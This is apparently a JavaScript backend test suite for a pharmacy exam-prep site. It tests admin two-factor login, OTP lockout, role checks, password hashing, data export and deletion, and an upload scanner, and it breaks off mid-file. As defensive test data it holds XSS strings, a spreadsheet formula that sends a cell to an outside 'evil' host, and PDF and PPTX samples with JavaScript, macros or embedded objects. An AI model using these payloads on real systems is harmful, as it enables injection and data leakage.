const { call, ok, book, sent, cacheStore, done, nodeCrypto } = require('./backend-harness.cjs');
const clearCache = () => { for (const k of Object.keys(cacheStore)) delete cacheStore[k]; };
const rowOf = (em) => book.EmailVerifications.rows.find(x => x[0] === em);
// v3.48 admin 2FA: password → emailed code → session
const adminLogin = (email, pw) => {
  const a = call({type:'verifyCode', email, code:pw, method:'password'});
  if (!a.otpRequired) return a;
  return call({type:'verifyCode', email, code:String(rowOf(email.trim().toLowerCase())[1])});
};
// v3.48 Create Admin confirmation code (fresh, single use)
const SUPER = 'admin@cprecnepal.org.np';
const actionCode = (tok) => { delete cacheStore['aotpts_' + SUPER]; call({type:'sendAdminActionCode', email:SUPER, token:tok}); return cacheStore['aotp_' + SUPER]; };
ok('diagnose boots & creates sheets', call({type:'diagnose'}).success);
book.AdminSettings.appendRow(['admin@cprecnepal.org.np','Super','Active','Admin','', "'secret99", new Date()]);
book.EmailVerifications.appendRow(['admin@cprecnepal.org.np','', 'Verified', '', '', 0, '', 'No','', 'Admin','Super','','','', '', '', '', '', 'ADMI1111', 0]);
book.EmailVerifications.appendRow(['Legacy@Gmail.com','', 'Verified', '', '', 0, '', 'No','', 'User','Leg','','','', '', '', '', '', 'LEGA2222', 0]);

// auth bypasses closed
ok('empty password rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:'', method:'password'}).success);
ok('empty code rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:''}).success);
ok('missing code param rejected', !call({type:'verifyCode', email:'legacy@gmail.com'}).success);
ok('whitespace code rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:'  '}).success);
clearCache();
ok('addAdminUser without token rejected', !call({type:'addAdminUser', email:'admin@cprecnepal.org.np', newEmail:'evil@x.com', role:'Admin', password:'hackhack'}).success);
ok('no admin row created by attacker', !book.AdminSettings.rows.some(r=>r[0]==='evil@x.com'));

let r = call({type:'verifyCode', email:' Admin@CPRECnepal.org.np ', code:'secret99', method:'password'});
ok('admin password alone gives NO session (2FA)', !r.success && r.otpRequired && !r.token, r);
ok('admin 2FA code emailed', sent.length===1 && /admin sign-in code/.test(sent[0].sub));
ok('admin code-only login (no password step) refused', (() => { delete cacheStore['pw2fa_' + SUPER]; return !call({type:'verifyCode', email:SUPER, code:String(rowOf(SUPER)[1])}).success; })());
ok('admin sendCode (OTP-only) refused', call({type:'sendCode', email:SUPER}).adminPasswordRequired === true);
r = adminLogin(' Admin@CPRECnepal.org.np ', 'secret99');
ok('super admin password + code login (case/space-insensitive email)', r.success && r.role==='Admin', r);
const adminTok = r.token;
ok('2FA code is one-time', !call({type:'verifyCode', email:SUPER, code:'000000'}).success && rowOf(SUPER)[1]==='');
sent.length = 0;

ok('register without accepting terms rejected (QA F-02)', !call({type:'registerUser', email:'Student@Gmail.com'}).success);
ok('registration requires a Diploma/Bachelor program', !call({type:'registerUser', acceptTerms:'yes', email:'Student@Gmail.com'}).success);
r = call({type:'registerUser', acceptTerms:'yes', termsVersion:'3.48', email:'Student@Gmail.com', ip:'=IMAGE("https://evil/?"&A2)', location:'<img src=x onerror=alert(1)>', referralCode:'admi1111', studyLevel:'diploma'});
ok('register ok', r.success, r);
const pend = book.PendingRequests.rows[1];
ok('pending email normalised', pend[1]==='student@gmail.com', pend);
ok('selected study level recorded on pending request', pend[7] === 'Diploma', pend);
ok('formula injection neutralised', String(pend[2]).startsWith('=IMAGE'), pend[2]);
ok('terms acceptance recorded', /^Yes · v3\.48 · \d{4}-/.test(String(pend[6])), pend[6]);
ok('duplicate register (case variant) blocked', !call({type:'registerUser', acceptTerms:'yes', email:'STUDENT@gmail.com', studyLevel:'diploma'}).success);
r = call({type:'approveUser', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'student@gmail.com'});
ok('approve ok + mail sent', r.success && sent.length===1, r);
ok('approved account inherits the requested study level', book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[22] === 'Diploma');
ok('approval mail has signature', sent[0].o.htmlBody.includes('Warm Regards') && sent[0].plain.includes('Support Team'));
ok('referral credited at approval', Number(book.EmailVerifications.rows[1][19])===1, book.EmailVerifications.rows[1]);
const code = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
ok('wrong code rejected', !call({type:'verifyCode', email:'student@gmail.com', code:'000000'}).success);
r = call({type:'verifyCode', email:'STUDENT@gmail.com', code});
ok('right code accepted', r.success && r.email==='student@gmail.com', r);
const stuTok = r.token;
ok('code is one-time (replay rejected)', !call({type:'verifyCode', email:'student@gmail.com', code}).success);
clearCache();

book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1] = 123456;
for (let i=0;i<5;i++) call({type:'verifyCode', email:'student@gmail.com', code:String(100000+i)});
ok('locked after 5 failures', !call({type:'verifyCode', email:'student@gmail.com', code:'123456'}).success);
ok('guessed-at code burned', book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]==='');
clearCache();

ok('weak password rejected (TC-AUTH-05)', !call({type:'updateProfile', email:'student@gmail.com', token:stuTok, newPassword:'123456'}).success);
r = call({type:'updateProfile', email:'student@gmail.com', token:stuTok, fullName:'=HYPERLINK("x")', phone:'0981234567', newPassword:'abc12345'});
ok('updateProfile ok', r.success, r);
const urow = book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com');
ok('name stored as text', urow[10]==='=HYPERLINK("x")', urow[10]);
ok('phone keeps leading zero', urow[16]==='0981234567', urow[16]);
ok('wrong program section cannot sign into this account', !call({type:'verifyCode', email:'student@gmail.com', code:'abc12345', method:'password', studyLevel:'bachelor'}).success);
r = call({type:'verifyCode', email:'student@gmail.com', code:'abc12345', method:'password', studyLevel:'diploma'});
ok('student password login works (no 2FA for non-admins)', r.success && r.role==='User' && r.studyLevel === 'Diploma', r);
const stuTok2 = r.token;
ok('old token invalid after new login', !call({type:'getProfile', email:'student@gmail.com', token:stuTok}).success);
r = call({type:'getProfile', email:'Student@gmail.com', token:stuTok2});
ok('getProfile ok', r.success);
ok('getProfile exposes the saved study level', r.profile.studyLevel === 'Diploma', r.profile);

ok('saveScore without token rejected', !call({type:'saveScore', email:'student@gmail.com', score:'5', total:'5', percentage:'100'}).success);
ok('saveScore with token ok', call({type:'saveScore', email:'student@gmail.com', token:stuTok2, subject:'Pharmacy', score:'4', total:'5', percentage:'80'}).success);
r = call({type:'getHistory', email:'student@gmail.com', token:stuTok2});
ok('history returns own score', r.success && r.history.length===1 && r.history[0].score===4, r);

ok('applyReferral without token rejected', !call({type:'applyReferral', email:'student@gmail.com', code:'ADMI1111'}).success);
ok('second referral rejected', !call({type:'applyReferral', email:'student@gmail.com', token:stuTok2, code:'LEGA2222'}).success);
ok('empty referral code rejected', !call({type:'applyReferral', email:'student@gmail.com', token:stuTok2, code:''}).success);
// a fresh user can apply once (lowercase code accepted)
clearCache();
const legTok = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'legacy@gmail.com', role:'User', password:'legacypw', otp:actionCode(adminTok)}) && call({type:'verifyCode', email:'legacy@gmail.com', code:'legacypw', method:'password'}).token;
r = call({type:'applyReferral', email:'legacy@gmail.com', token:legTok, code:'admi1111'});
ok('first referral applies (case-insensitive code)', r.success, r);
ok('self-referral blocked', !call({type:'applyReferral', email:'legacy@gmail.com', token:legTok, code:'LEGA2222'}).success);

r = call({type:'uploadAvatar', email:'student@gmail.com', token:stuTok2, base64Data:'QUJD', mimeType:'x" onerror="alert(1)'});
ok('avatar mime forced to image/jpeg', r.success && r.url==='data:image/jpeg;base64,QUJD', r);
ok('avatar non-base64 rejected', !call({type:'uploadAvatar', email:'student@gmail.com', token:stuTok2, base64Data:'"><script>', mimeType:'image/png'}).success);

ok('addAdminUser without confirmation code rejected', !call({type:'addAdminUser', email:SUPER, token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw1'}).success);
let ac = actionCode(adminTok);
ok('confirmation code emailed to super admin', !!ac && sent.some(m => m.to===SUPER && /admin confirmation code/.test(m.sub)));
ok('wrong confirmation code rejected', !call({type:'addAdminUser', email:SUPER, token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw1', otp:'000000'}).success);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'Staff@CPRECnepal.org.np', fullName:'Staff', role:'Admin', password:'staffpw1', otp:ac});
ok('addAdminUser with token + code ok', r.success, r);
ok('confirmation code single-use', !call({type:'addAdminUser', email:SUPER, token:adminTok, newEmail:'other@cprecnepal.org.np', role:'Admin', password:'otherpw1', otp:ac}).success);
ok('Create Admin audited', book.AuditLog.rows.some(x => x[2]==='createAccount' && x[3]==='staff@cprecnepal.org.np' && x[1]===SUPER));
const srow = book.EmailVerifications.rows.find(x=>x[0]==='staff@cprecnepal.org.np');
ok('new admin row columns correct', srow && srow[5]===0 && srow[6]==='' && srow[9]==='Admin' && /^h1\$200\$/.test(srow[14]) && !String(srow[14]).includes('staffpw1'), srow);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'User', password:'staffpw2', otp:actionCode(adminTok)});
ok('re-adding updates instead of duplicating', r.success && book.EmailVerifications.rows.filter(x=>x[0]==='staff@cprecnepal.org.np').length===1 && book.AdminSettings.rows.filter(x=>x[0]==='staff@cprecnepal.org.np').length===1, r);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw2', otp:actionCode(adminTok)});
ok('staff admin password alone gives no session', !call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'staffpw2', method:'password'}).token);
clearCache();
const st = adminLogin('staff@cprecnepal.org.np', 'staffpw2');
ok('admin (non-super) can log in with password + code', st.success && st.role==='Admin', st);
ok('non-super admin cannot request action codes', !call({type:'sendAdminActionCode', email:'staff@cprecnepal.org.np', token:st.token}).success);
ok('non-super admin cannot add admins', !call({type:'addAdminUser', email:'staff@cprecnepal.org.np', token:st.token, newEmail:'x@y.com', password:'abcdefgh1'}).success);
ok('admin endpoint works for staff admin', call({type:'getUsers', email:'staff@cprecnepal.org.np', token:st.token}).success);
ok('admin endpoint rejects student', !call({type:'getUsers', email:'student@gmail.com', token:stuTok2}).success);

book.MCQs.rows.length = 1;
r = call({type:'addMCQ', email:'admin@cprecnepal.org.np', token:adminTok, subject:'Pharmacy', college:'Set 1', qnumber:'1', question:'-ve charge carrier?', optionA:'+1', optionB:'-1', optionC:'0', optionD:'=2', answer:'B'});
ok('addMCQ ok', r.success, r);
ok('getMCQs anonymous rejected', !call({type:'getMCQs'}).success);
ok('addMCQ audited with snapshot', (() => { const a = book.AuditLog.rows.filter(x => x[2]==='addMCQ').pop(); return a && a[3]==='1' && JSON.parse(a[4]).question==='-ve charge carrier?'; })());
r = call({type:'getMCQs', email:'student@gmail.com', token:stuTok2});
ok('MCQ text with leading - + = preserved', r.mcqs.length===1 && r.mcqs[0].q==='-ve charge carrier?' && r.mcqs[0].options.join('|')==='+1|-1|0|=2', r.mcqs);
call({type:'addMCQ', email:SUPER, token:adminTok, subject:'Pharmacy', college:'Dip Set', qnumber:'2', question:'Diploma-only item', optionA:'A', optionB:'B', optionC:'C', optionD:'D', answer:'A', programLevel:'diploma'});
call({type:'addMCQ', email:SUPER, token:adminTok, subject:'Pharmacy', college:'Bach Set', qnumber:'3', question:'Bachelor-only item', optionA:'A', optionB:'B', optionC:'C', optionD:'D', answer:'A', programLevel:'bachelor'});
r = call({type:'getMCQs', email:'student@gmail.com', token:stuTok2});
ok('tagged questions are filtered to the account program while shared questions stay visible', r.mcqs.some(q=>q.q==='-ve charge carrier?') && r.mcqs.some(q=>q.q==='Diploma-only item') && !r.mcqs.some(q=>q.q==='Bachelor-only item'), r.mcqs.map(q=>q.q));
ok('deleteMCQ ok', call({type:'deleteMCQ', email:'admin@cprecnepal.org.np', token:adminTok, qnumber:'1'}).success);
ok('deleteMCQ audited with full row snapshot', (() => { const a = book.AuditLog.rows.filter(x => x[2]==='deleteMCQ').pop(); const j = a && JSON.parse(a[4]); return j && j.Question==='-ve charge carrier?' && j.OptionD==='=2' && a[1]===SUPER; })());
call({type:'deleteMCQ', email:SUPER, token:adminTok, qnumber:'2'});
call({type:'deleteMCQ', email:SUPER, token:adminTok, qnumber:'3'});
ok('student cannot deleteMCQ (TC-RBAC-04)', !call({type:'deleteMCQ', email:'student@gmail.com', token:stuTok2, qnumber:'1'}).success);

clearCache();
book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[3] = '';
r = call({type:'sendCode', email:'Student@gmail.com'});
ok('sendCode ok', r.success, r);
ok('sendCode throttled within 60s', !call({type:'sendCode', email:'student@gmail.com'}).success);
ok('sendCode unknown email', !call({type:'sendCode', email:'nobody@gmail.com'}).success);
const otp = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
cacheStore['otpsent_student@gmail.com'] = String(Date.now() - 11 * 60000);
ok('OTP expires after 10 minutes (TC-AUTH-03)', /expired/.test(call({type:'verifyCode', email:'student@gmail.com', code:otp}).message || ''));
book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[3] = '';
call({type:'sendCode', email:'student@gmail.com'});
const otp2 = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
ok('OTP login', call({type:'verifyCode', email:'student@gmail.com', code:otp2}).success);
ok('toggleBlock + blocked login refused', call({type:'toggleBlock', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'Student@gmail.com'}).success && !call({type:'verifyCode', email:'student@gmail.com', code:'123456', method:'password'}).success);
// ---- v3.50 login smoothness ----
call({type:'toggleBlock', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'Student@gmail.com'}); // unblock
clearCache();
rowOf('student@gmail.com')[3] = new Date(); rowOf('student@gmail.com')[2] = 'Verified'; rowOf('student@gmail.com')[1] = '';
r = call({type:'sendCode', email:'student@gmail.com'});
ok('recent sign-in does not block requesting a code', r.success, r);
r = call({type:'sendCode', email:'student@gmail.com'});
ok('resend within 60 s → cooldown + seconds left (code still valid)', !r.success && r.cooldown === true && r.wait > 0 && r.wait <= 60, r);
const spaced = String(rowOf('student@gmail.com')[1]).replace(/^(\d{3})(\d{3})$/, '$1 $2');
r = call({type:'verifyCode', email:'student@gmail.com', code:spaced});
ok('code pasted as "123 456" accepted', r.success, r);
clearCache();
r = call({type:'verifyCode', email:'student@gmail.com', code:' abc12345 ', method:'password'});
ok('password with stray spaces accepted', r.success, r);
ok('wrong password still rejected', !call({type:'verifyCode', email:'student@gmail.com', code:'abc1234', method:'password'}).success);
ok('spaces-only password rejected', !call({type:'verifyCode', email:'student@gmail.com', code:'   ', method:'password'}).success);
clearCache();
// ---- v3.49 ----
const b32d = (str) => { const A = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567'; let bits = 0, val = 0; const out = []; for (const c of str) { val = (val << 5) | A.indexOf(c); bits += 5; if (bits >= 8) { out.push((val >>> (bits - 8)) & 255); bits -= 8; } } return Buffer.from(out); };
const totp = (secret, off = 0) => { const b = Buffer.alloc(8); b.writeBigUInt64BE(BigInt(Math.floor(Date.now() / 30000) + off)); const h = nodeCrypto.createHmac('sha1', b32d(secret)).update(b).digest(); const o = h[19] & 15; return String((((h[o] & 127) << 24) | (h[o + 1] << 16) | (h[o + 2] << 8) | h[o + 3]) % 1000000).padStart(6, '0'); };

// busy lock: writes refused (retryable), reads still served
global.__lockFree = false;
ok('write refused with busy flag when lock is taken', call({type:'saveScore', email:'student@gmail.com', token:'x', score:'1', total:'1', percentage:'100'}).busy === true);
ok('read still served when lock is taken', call({type:'getMCQs'}).busy !== true);
global.__lockFree = true;

// retention purge
const old = new Date(Date.now() - 200 * 86400000), fresh = new Date();
book.CodeBackups.rows.splice(1, 0, ['old@x.com', 1, old, '', '', '']);
book.DeniedLogins.rows.splice(1, 0, [old, '', '', 'Not Registered: old@x.com']);
book.UserActivity.rows.splice(1, 0, [old, 'old@x.com', 'Login', '', '', '']);
book.UserActivity.rows.push([fresh, 'new@x.com', 'Login', '', '', '']);
book.PendingRequests.rows.splice(1, 0, [old, 'oldreq@x.com', '1.2.3.4', 'Kathmandu', 'Approved', '', 'Yes']);
delete cacheStore['purge_ts']; call({type:'diagnose'});
ok('old security logs purged (30/90/180 days)', !book.CodeBackups.rows.some(r => r[0]==='old@x.com') && !book.DeniedLogins.rows.some(r => String(r[3]).includes('old@x.com')) && !book.UserActivity.rows.some(r => r[1]==='old@x.com'));
const oldReq = book.PendingRequests.rows.find(r => r[1]==='oldreq@x.com');
ok('old request IP/location blanked, consent kept', oldReq && oldReq[2]==='' && oldReq[3]==='' && oldReq[6]==='Yes');
ok('recent logs kept', book.UserActivity.rows.some(r => r[1]==='new@x.com'));

// self-service: fresh user registered via a referral
clearCache();
call({type:'registerUser', acceptTerms:'yes', email:'del@gmail.com', referralCode:'ADMI1111', studyLevel:'bachelor'});
call({type:'approveUser', email:SUPER, token:adminTok, targetEmail:'del@gmail.com'});
const refBefore = Number(rowOf(SUPER)[19]);
const delTok = call({type:'verifyCode', email:'del@gmail.com', code:String(rowOf('del@gmail.com')[1])}).token;
call({type:'saveScore', email:'del@gmail.com', token:delTok, subject:'Pharmacy', score:'3', total:'5', percentage:'60'});
r = call({type:'exportMyData', email:'del@gmail.com', token:delTok});
ok('export: own data, history, referrer, consent', r.success && r.data.account.email==='del@gmail.com' && r.data.quizHistory.length===1 && r.data.referredBy===SUPER && /^Yes/.test(r.data.registration.termsAccepted), r);
ok('export never contains secrets', !/password"\s*:\s*"|token|"code"/i.test(JSON.stringify(r.data).replace(/hasPassword/g, '')) );
ok('export requires session', !call({type:'exportMyData', email:'del@gmail.com'}).success);
// v3.76: cells typed by hand / older formats ("13/12/2026", "--", "Online") made the
// whole export fail with "Server error" (RangeError: Invalid time value)
{
  const vr = rowOf('del@gmail.com'), keep = [vr[3], vr[11], vr[12]];
  vr[3] = '13/12/2026 10:15'; vr[12] = '--'; clearCache();
  book.QuizHistory.appendRow(['25/11/2026', 'del@gmail.com', 'Pharmacology', 'Set 1', 4, 5, 80]);
  book.UserActivity.appendRow(['yesterday', 'del@gmail.com', 'Login', '', '', '']);
  book.PendingRequests.appendRow(['n/a', 'del@gmail.com', '', '', 'Approved', '', '']);
  r = call({type:'exportMyData', email:'del@gmail.com', token:delTok});
  ok('v3.76: export works when a date cell holds text (kept as written)', r.success && r.data.account.lastVerified === '13/12/2026 10:15' && r.data.account.lastActive === '--' && r.data.quizHistory.some(h => h.date === '25/11/2026') && r.data.activity.some(a => a.date === 'yesterday'), r);
  ok('v3.76: real dates still exported as ISO', r.success && /^\d{4}-\d\d-\d\dT/.test(r.data.quizHistory[0].date), r.data && r.data.quizHistory);
  vr[3] = keep[0]; vr[11] = keep[1]; vr[12] = keep[2];
  book.QuizHistory.rows.pop(); book.UserActivity.rows.pop(); book.PendingRequests.rows.pop(); clearCache();
}
r = call({type:'removeMyReferral', email:'del@gmail.com', token:delTok});
ok('referral link removed + referrer un-credited', r.success && r.removed===1 && Number(rowOf(SUPER)[19])===refBefore - 1 && !book.Referrals.rows.some(x => x[2]==='del@gmail.com'), r);
ok('admin cannot self-delete', !call({type:'requestAccountDeletion', email:SUPER, token:adminTok}).success);
ok('deletion code requested', call({type:'requestAccountDeletion', email:'del@gmail.com', token:delTok}).success && !!cacheStore['del_del@gmail.com']);
ok('wrong deletion code rejected', !call({type:'deleteMyAccount', email:'del@gmail.com', token:delTok, code:'000000'}).success && !!rowOf('del@gmail.com'));
r = call({type:'deleteMyAccount', email:'del@gmail.com', token:delTok, code:cacheStore['del_del@gmail.com']});
ok('account + data erased', r.success && !rowOf('del@gmail.com') && !book.QuizHistory.rows.some(x => x[1]==='del@gmail.com') && !book.PendingRequests.rows.some(x => x[1]==='del@gmail.com') && !book.UserActivity.rows.some(x => x[1]==='del@gmail.com'), r);
ok('deletion audited without the email', book.AuditLog.rows.some(x => x[2]==='deleteAccount' && /^sha256:[0-9a-f]{64}$/.test(x[3])) && !book.AuditLog.rows.some(x => String(x[3]).includes('del@gmail.com')));

// authenticator app (TOTP) for admins
clearCache();
const st2 = adminLogin('staff@cprecnepal.org.np', 'staffpw2');
ok('student cannot set up TOTP', !call({type:'totpSetup', email:'student@gmail.com', token:stuTok2}).success);
r = call({type:'totpSetup', email:'staff@cprecnepal.org.np', token:st2.token});
ok('TOTP setup returns secret + otpauth URI', r.success && /^[A-Z2-7]{32}$/.test(r.secret) && r.uri.startsWith('otpauth://totp/'), r);
const sec = r.secret;
ok('wrong TOTP confirm rejected', !call({type:'totpConfirm', email:'staff@cprecnepal.org.np', token:st2.token, code:'000000'}).success);
ok('TOTP confirm with app code', call({type:'totpConfirm', email:'staff@cprecnepal.org.np', token:st2.token, code:totp(sec)}).success && rowOf('staff@cprecnepal.org.np')[20]===sec);
ok('profile shows totpEnabled, never the secret', (() => { const p = call({type:'getProfile', email:'staff@cprecnepal.org.np', token:st2.token}).profile; return p.totpEnabled === true && !JSON.stringify(p).includes(sec); })());
clearCache(); sent.length = 0;
r = call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'staffpw2', method:'password'});
ok('TOTP admin: password → app code requested, no email sent', r.otpRequired && r.totp && sent.length===0, r);
ok('TOTP admin: email-style random code rejected', !call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'123456'}).success);
const tcode = totp(sec, 1);
r = call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:tcode});
ok('TOTP admin: password + app code → session', r.success && r.role==='Admin', r);
call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'staffpw2', method:'password'});
ok('TOTP code cannot be replayed', !call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:tcode}).success);
ok('TOTP disable needs a valid code', !call({type:'totpDisable', email:'staff@cprecnepal.org.np', token:r.token, code:'000000'}).success);

ok('diagnose reports version', call({type:'diagnose'}).version === '3.90');
ok('unknown type handled', call({type:'nope'}).message==='Invalid Request');
// ---- v3.51: hashed passwords, session expiry, diagnose, upload scan ----
{
  const allPw = [...book.EmailVerifications.rows.slice(1).map(x => x[14]), ...book.AdminSettings.rows.slice(1).map(x => x[5])].filter(v => v !== '' && v !== undefined);
  ok('passwords set or used so far are stored hashed', ['admin@cprecnepal.org.np','student@gmail.com','staff@cprecnepal.org.np'].every(em => /^h1\$/.test(String(rowOf(em)[14] || 'h1$'))));
  // legacy plain-text password → works once, then re-saved hashed
  book.EmailVerifications.appendRow(['old@pw.com','', 'Verified', '', '', 0, '', 'No','', 'User','Old','','','', 'oldpass12', '', '', '', 'OLDP1111', 0]);
  clearCache();
  let q = call({type:'verifyCode', email:'old@pw.com', code:'oldpass12', method:'password'});
  ok('legacy plain-text password still signs in', q.success, q);
  ok('…and is upgraded to a hash', /^h1\$/.test(rowOf('old@pw.com')[14]));
  ok('hashed password signs in', call({type:'verifyCode', email:'old@pw.com', code:'oldpass12', method:'password'}).success);
  ok('hashed password: stray spaces tolerated', call({type:'verifyCode', email:'old@pw.com', code:' oldpass12 ', method:'password'}).success);
  ok('hashed password: wrong one rejected', !call({type:'verifyCode', email:'old@pw.com', code:'oldpass13', method:'password'}).success);
  clearCache();
  ok('hash value itself is not a password', !call({type:'verifyCode', email:'old@pw.com', code:rowOf('old@pw.com')[14], method:'password'}).success);
  // background migration batch
  book.EmailVerifications.appendRow(['batch@pw.com','', 'Verified', '', '', 0, '', 'No','', 'User','B','','','', 'batchpass1', '', '', '', 'BATC1111', 0]);
  clearCache(); call({type:'diagnose'});
  ok('background batch hashes remaining plain-text passwords', /^h1\$/.test(rowOf('batch@pw.com')[14]));
  clearCache();
  ok('batch-hashed password still works', call({type:'verifyCode', email:'batch@pw.com', code:'batchpass1', method:'password'}).success);
  // session expiry
  clearCache();
  const sTok = call({type:'verifyCode', email:'old@pw.com', code:'oldpass12', method:'password'}).token;
  ok('fresh session works', call({type:'getProfile', email:'old@pw.com', token:sTok}).success);
  rowOf('old@pw.com')[11] = new Date(Date.now() - 25 * 3600000);
  ok('student session still valid after 25 hours', call({type:'getProfile', email:'old@pw.com', token:sTok}).success);
  rowOf('old@pw.com')[11] = new Date(Date.now() - 31 * 86400000);
  q = call({type:'getProfile', email:'old@pw.com', token:sTok});
  ok('student session expires after 30 days', !q.success && q.sessionExpired === true && /expired/.test(q.message));
  ok('expired token wiped', rowOf('old@pw.com')[4] === '');
  clearCache();
  const aTok = adminLogin('admin@cprecnepal.org.np', 'secret99').token;
  rowOf('admin@cprecnepal.org.np')[11] = new Date(Date.now() - 25 * 3600000);
  ok('admin session expires after 24 hours', call({type:'getUsers', email:'admin@cprecnepal.org.np', token:aTok}).sessionExpired === true);
  ok('…and the admin-sheet token is wiped too', book.AdminSettings.rows.find(x => x[0]==='admin@cprecnepal.org.np')[4] === '');
  rowOf('old@pw.com')[4] = 'legacyTok'; rowOf('old@pw.com')[11] = '';
  ok('pre-upgrade session (no sign-in time) keeps working', call({type:'getProfile', email:'old@pw.com', token:'legacyTok'}).success && rowOf('old@pw.com')[11] !== '');
  // diagnose
  q = call({type:'diagnose'});
  ok('anonymous diagnose: version only, no sheet details', q.success && q.version && !q.sheets && !q.spreadsheet);
  clearCache();
  const dTok = adminLogin('admin@cprecnepal.org.np', 'secret99').token;
  ok('admin diagnose: full report', !!call({type:'diagnose', email:'admin@cprecnepal.org.np', token:dTok}).sheets);
  // upload scan
  const up = (id, buf) => {
    const b64 = buf.toString('base64');
    call({type:'uploadPdfChunk', email:'admin@cprecnepal.org.np', token:dTok, id, part:0, pdfData:b64});
    return call({type:'uploadPdfFinalize', email:'admin@cprecnepal.org.np', token:dTok, id, name:'T', parts:1, hash: nodeCrypto.createHash('sha256').update(buf).digest('hex')});
  };
  const cleanPdf = Buffer.from('%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF');
  q = up('p1', cleanPdf);
  ok('clean PDF published', q.success, q);
  q = up('p2', Buffer.from('%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj\n%%EOF'));
  ok('PDF with JavaScript refused', !q.success && /JavaScript/.test(q.message), q);
  ok('…its chunks are deleted', !book.PdfChunks.rows.some(x => x[0] === 'p2'));
  ok('…and the refusal is audited', book.AuditLog.rows.some(x => x[2] === 'rejectUpload' && x[3] === 'p2'));
  q = up('p3', Buffer.from('%PDF-1.4\n<< /S /J#61vaScript >>\n%%EOF'));
  ok('hex-escaped /J#61vaScript refused', !q.success, q);
  q = up('p4', Buffer.from('%PDF-1.4\n<< /Type /Filespec /EF << /F 3 0 R >> /EmbeddedFiles 4 0 R >>\n%%EOF'));
  ok('PDF with embedded files refused', !q.success, q);
  q = up('p5', Buffer.from('MZ\x90\x00 this is an exe pretending'));
  ok('non-PDF/PPTX refused', !q.success && /only PDF or PowerPoint/.test(q.message), q);
  // minimal ZIPs via a tiny store-only zip writer
  const zip = (names) => {
    const local = [], central = []; let off = 0;
    for (const n of names) {
      const nb = Buffer.from(n), data = Buffer.from('x');
      const lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(nb.length, 26); lh.writeUInt32LE(1, 18); lh.writeUInt32LE(1, 22);
      local.push(lh, nb, data);
      const ch = Buffer.alloc(46); ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(nb.length, 28); ch.writeUInt32LE(off, 42); ch.writeUInt32LE(1, 20); ch.writeUInt32LE(1, 24);
      central.push(ch, nb); off += 30 + nb.length + 1;
    }
    const cd = Buffer.concat(central), eo = Buffer.alloc(22);
    eo.writeUInt32LE(0x06054b50, 0); eo.writeUInt16LE(names.length, 8); eo.writeUInt16LE(names.length, 10); eo.writeUInt32LE(cd.length, 12); eo.writeUInt32LE(off, 16);
    return Buffer.concat([...local, cd, eo]);
  };
  q = up('z1', zip(['[Content_Types].xml', 'ppt/presentation.xml', 'ppt/slides/slide1.xml']));
  ok('clean PPTX published', q.success, q);
  q = up('z2', zip(['[Content_Types].xml', 'ppt/presentation.xml', 'ppt/vbaProject.bin']));
  ok('PPTX with macros refused', !q.success && /macros/.test(q.message), q);
  q = up('z3', zip(['[Content_Types].xml', 'ppt/presentation.xml', 'ppt/embeddings/oleObject1.bin']));
  ok('PPTX with OLE object refused', !q.success, q);
  q = up('z4', zip(['[Content_Types].xml', 'word/document.xml']));
  ok('non-PowerPoint ZIP (e.g. .docx) refused', !q.success, q);
  // emails: no duplicate support line, no site link
  sent.length = 0; clearCache(); call({type:'sendCode', email:'batch@pw.com'});
  const m = sent[0];
  ok('email: single support address line, no site link', m && (m.o.htmlBody.match(/support@aushadhi\.cprecnepal\.org\.np<\/a>/g) || []).length === 1 && !/Support:/.test(m.o.htmlBody) && !/https:\/\/aushadhi\.cprecnepal\.org\.np\/"/.test(m.o.htmlBody) && !/🌐/.test(m.plain), m && m.o.htmlBody.slice(-600));
  // study sets served via getMCQs
  global.STUDY_SETS_DATA_ = [{ q: 'Study Q?', options: ['a','b','c','d'], answer: 'A', subject: 'Pharmacy', college: 'Social Pharmacy', qnumber: 1 }];
  clearCache();
  const gTok = call({type:'verifyCode', email:'batch@pw.com', code:'batchpass1', method:'password'}).token;
  q = call({type:'getMCQs', email:'batch@pw.com', token:gTok});
  ok('getMCQs includes server-side study sets for signed-in users', q.success && q.mcqs.some(x => x.q === 'Study Q?'));
  ok('…never for anonymous callers', !call({type:'getMCQs'}).success);
  delete global.STUDY_SETS_DATA_;
  clearCache();
}

// ---- v3.52: retry-safe POST → GET fallback ----
{
  const post = (p) => JSON.parse(doPost({ parameter: p }).getContent());
